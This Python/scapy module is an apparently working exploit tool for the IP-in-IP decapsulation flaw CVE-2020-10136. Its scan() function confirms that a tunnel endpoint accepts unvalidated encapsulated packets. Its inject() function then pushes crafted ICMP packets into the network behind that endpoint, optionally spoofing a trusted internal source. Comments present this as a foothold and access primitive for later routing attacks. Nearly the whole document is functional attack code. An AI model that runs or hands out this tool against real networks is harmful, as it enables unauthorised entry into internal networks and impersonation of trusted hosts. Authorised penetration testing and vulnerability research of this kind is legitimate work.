"""IP-in-IP tunnel-injection reconnaissance.

IP-in-IP (RFC 2003) encapsulates an inner IPv4 packet directly inside an outer
IPv4 packet -- no shim header, no key, just **IP protocol 4**. A tunnel endpoint
that receives such a packet strips the outer header and routes the inner packet
onward. The weakness -- CVE-2020-10136, part of the same CERT/CC family as the
GRE flaw (VU#199397) -- is that many endpoints decapsulate **any** IP-in-IP
packet addressed to them without checking that the outer source IP is their
configured tunnel peer. So a host with mere IP reachability to such an endpoint
can wrap an inner packet of its choosing in an outer IPv4 header, send it to the
endpoint, and have it injected into the network **behind** the endpoint.

This is the IP-in-IP sibling of the GRE track (``protocols.gre``) and the VXLAN
work: same decapsulate-and-route primitive, even simpler on the wire because
there is no GRE header or key to craft. 6in4/SIT (IP protocol 41, inner IPv6,
CVE-2025-23018) is the IPv6-inner member of the same family and a natural future
addition to this module.

``scan()`` proves an endpoint decapsulates unvalidated by sending an IP-in-IP
packet whose inner source is our own (reachable) address and watching for the
echo reply to come back **un-encapsulated** -- the signature of
decapsulate-and-route. Keep it to a single authorised target.
"""

from scapy.all import (
    IP, ICMP, AsyncSniffer, conf, get_if_addr, L3RawSocket,
)

import ipaddress
import random
import subprocess
import time as _time

import sys
sys.path.append("..")

# IP protocol number for IPv4-in-IPv4 encapsulation (RFC 2003).
IPIP_PROTO = 4


def encapsulate(target_ip, inner_pkt, ttl=64):
    """Wrap an inner IPv4 packet in an outer IPv4 header addressed to ``target_ip``.

    ``inner_pkt`` is a scapy packet starting at the IP layer (the inner payload).
    IP-in-IP has no shim header: the outer IPv4 header (``proto`` 4) is followed
    immediately by the inner IP packet. Returns the full outer/inner packet,
    ready to ``send()`` at L3.
    """
    return IP(dst=target_ip, ttl=ttl, proto=IPIP_PROTO) / inner_pkt


def build_icmp_probe(target_ip, inner_src, inner_dst, ident=None, seq=0):
    """Craft an IP-in-IP-encapsulated ICMP echo request for scanning ``target_ip``.

    The inner packet is ``IP(src=inner_src, dst=inner_dst)/ICMP(echo)``. Set
    ``inner_src`` to an address that routes back to you: if the endpoint
    decapsulates and routes the inner packet, ``inner_dst`` answers and the echo
    reply returns to ``inner_src`` as an ordinary (un-encapsulated) IP packet --
    the proof that the endpoint decapsulated unvalidated IP-in-IP.
    """
    if ident is None:
        ident = random.randint(0, 0xFFFF)
    inner = IP(src=inner_src, dst=inner_dst) / ICMP(type=8, id=ident, seq=seq)
    pkt = encapsulate(target_ip, inner)
    return pkt, ident


def parse_echo_reply(packet, inner_src, inner_dst=None, ident=None):
    """Return reply intel if ``packet`` is an ICMP echo reply to our probe, else None.

    A decapsulated-and-routed probe comes back as a plain ICMP echo reply
    addressed to ``inner_src`` (our probe's inner source). We match on that, and
    optionally on the responder ``inner_dst`` and the ICMP ``ident`` so a probe's
    reply can't be confused with unrelated ICMP. Returns a dict with the
    responder IP and the ICMP id/seq.
    """
    if not packet.haslayer(IP) or not packet.haslayer(ICMP):
        return None
    ip = packet[IP]
    icmp = packet[ICMP]
    # ICMP type 0 == echo reply.
    if icmp.type != 0:
        return None
    if ip.dst != inner_src:
        return None
    if inner_dst is not None and ip.src != inner_dst:
        return None
    if ident is not None and getattr(icmp, 'id', None) != ident:
        return None
    return {'responder': ip.src, 'id': getattr(icmp, 'id', None),
            'seq': getattr(icmp, 'seq', None)}


def inner_probe_targets(overlay_cidr):
    """Pick inner ICMP target(s) for a suspected network behind the endpoint.

    Given the subnet you expect behind the endpoint, probe the two addresses most
    likely to answer: the first usable host (``.1``, the typical gateway/SVI) and
    the last usable host. Returns a list of target IP strings.
    """
    net = ipaddress.ip_network(str(overlay_cidr), strict=False)
    hosts = list(net.hosts())
    if not hosts:
        return [str(net.network_address)]
    targets = [str(hosts[0])]
    if len(hosts) > 1:
        targets.append(str(hosts[-1]))
    return targets


def _default_inner_src(iface, inner_src=None):
    """Our reachable source address for probe replies (iface IP unless overridden)."""
    if inner_src:
        return inner_src
    try:
        return get_if_addr(iface)
    except Exception:
        return conf.route.route('0.0.0.0')[1]


def _send(pkt, iface, count=1):
    """Send an outer-IP packet, letting the kernel route and resolve the next hop.

    scapy's default L3 socket resolves the destination MAC itself and silently
    falls back to a broadcast frame when it can't (e.g. ARP not yet cached),
    which many endpoints ignore. A kernel raw socket (L3RawSocket) hands the
    packet to the OS so routing and ARP/neighbour resolution happen normally --
    correct for both on-link and routed IP-in-IP endpoints.
    """
    sock = L3RawSocket(iface=iface)
    try:
        for _ in range(count):
            sock.send(pkt)
    finally:
        sock.close()


def scan(target_ip, inner_targets, iface, inner_src=None, timeout=2.0,
         progress=None):
    """Test whether ``target_ip`` decapsulates unvalidated IP-in-IP and routes inward.

    For each inner target send an IP-in-IP-wrapped ICMP echo and listen for the
    reply to return to ``inner_src`` un-encapsulated. Returns a list of hit dicts:
    ``{inner_target, responder, id}``. An empty list means no decapsulation was
    observed (endpoint not vulnerable, or the probe was filtered).

    ``progress`` is an optional callable(inner_target, hit_or_None).
    """
    src = _default_inner_src(iface, inner_src)
    # Listen for echo replies addressed back to our inner source.
    bpf = 'icmp and dst host {}'.format(src)
    sniffer = AsyncSniffer(iface=iface, filter=bpf, store=True)
    sniffer.start()
    _time.sleep(0.3)

    sent = []  # (inner_target, ident)
    for inner_dst in inner_targets:
        pkt, ident = build_icmp_probe(target_ip, src, inner_dst)
        _send(pkt, iface, count=2)
        sent.append((inner_dst, ident))

    _time.sleep(timeout)
    captured = sniffer.stop() or []

    hits = []
    seen = set()
    for inner_dst, ident in sent:
        hit = None
        for pkt in captured:
            info = parse_echo_reply(pkt, src, inner_dst=inner_dst, ident=ident)
            if info:
                dedup = (info['responder'], ident)
                if dedup in seen:
                    continue
                seen.add(dedup)
                hit = {'inner_target': inner_dst, 'responder': info['responder'],
                       'id': ident}
                hits.append(hit)
                break
        if progress:
            progress(inner_dst, hit)
    return hits


# ---------------------------------------------------------------------------
# Phase 2 -- injection
#
# Once scan() confirms an endpoint decapsulates unvalidated IP-in-IP, the same
# flaw lets us act *on* the network behind it, not just prove reachability.
# inject() encapsulates an inner packet of our choosing and sends it to the
# endpoint, which decapsulates and routes it inward. The inner source is ours to
# set: left as our own address it round-trips (a live foothold, captured when
# --ipip-listen is on); set to a *trusted internal* address it spoofs that host
# onto the segment one-way -- traffic appearing to originate inside the far
# network. This is the access primitive the routing follow-through (Phase 3,
# --ipip-connect) will build on, exactly as in the GRE track.
# ---------------------------------------------------------------------------


def build_icmp_inner(inner_src, inner_dst, ident=None, seq=0, payload=b''):
    """Inner ICMP echo request for injection (IP(src,dst)/ICMP[/payload])."""
    if ident is None:
        ident = random.randint(0, 0xFFFF)
    pkt = IP(src=inner_src, dst=inner_dst) / ICMP(type=8, id=ident, seq=seq)
    if payload:
        pkt = pkt / payload
    return pkt, ident


def inject(target_ip, inner_src, inner_dst, iface, count=3, interval=0.3,
           listen=0.0, progress=None):
    """Inject an IP-in-IP-encapsulated ICMP echo into the network behind ``target_ip``.

    Sends ``count`` encapsulated echo requests ``IP(inner_src -> inner_dst)`` to
    the endpoint, ``interval`` seconds apart. ``inner_src`` can be spoofed to a
    trusted internal host (one-way injection) or left as our reachable address.
    If ``listen`` > 0 a sniffer runs for replies to ``inner_src`` and the
    captured responders are returned.

    Returns ``{'sent': n, 'ident': id, 'replies': [{'responder', 'seq'}, ...]}``.
    ``progress`` is an optional callable(seq_index, total).
    """
    _, ident = build_icmp_inner(inner_src, inner_dst)  # one ident for the run

    sniffer = None
    if listen and listen > 0:
        bpf = 'icmp and dst host {} and src host {}'.format(inner_src, inner_dst)
        sniffer = AsyncSniffer(iface=iface, filter=bpf, store=True)
        sniffer.start()
        _time.sleep(0.3)

    sent = 0
    for seq in range(count):
        inner, _ = build_icmp_inner(inner_src, inner_dst, ident=ident, seq=seq)
        pkt = encapsulate(target_ip, inner)
        _send(pkt, iface, count=1)
        sent += 1
        if progress:
            progress(seq + 1, count)
        if seq + 1 < count:
            _time.sleep(interval)

    replies = []
    if sniffer is not None:
        _time.sleep(max(0.0, float(listen)))
        captured = sniffer.stop() or []
        seen = set()
        for pkt in captured:
            info = parse_echo_reply(pkt, inner_src, inner_dst=inner_dst, ident=ident)
            if info and info['seq'] not in seen:
                seen.add(info['seq'])
                replies.append({'responder': info['responder'], 'seq': info['seq']})

    return {'sent': sent, 'ident': ident, 'replies': replies}
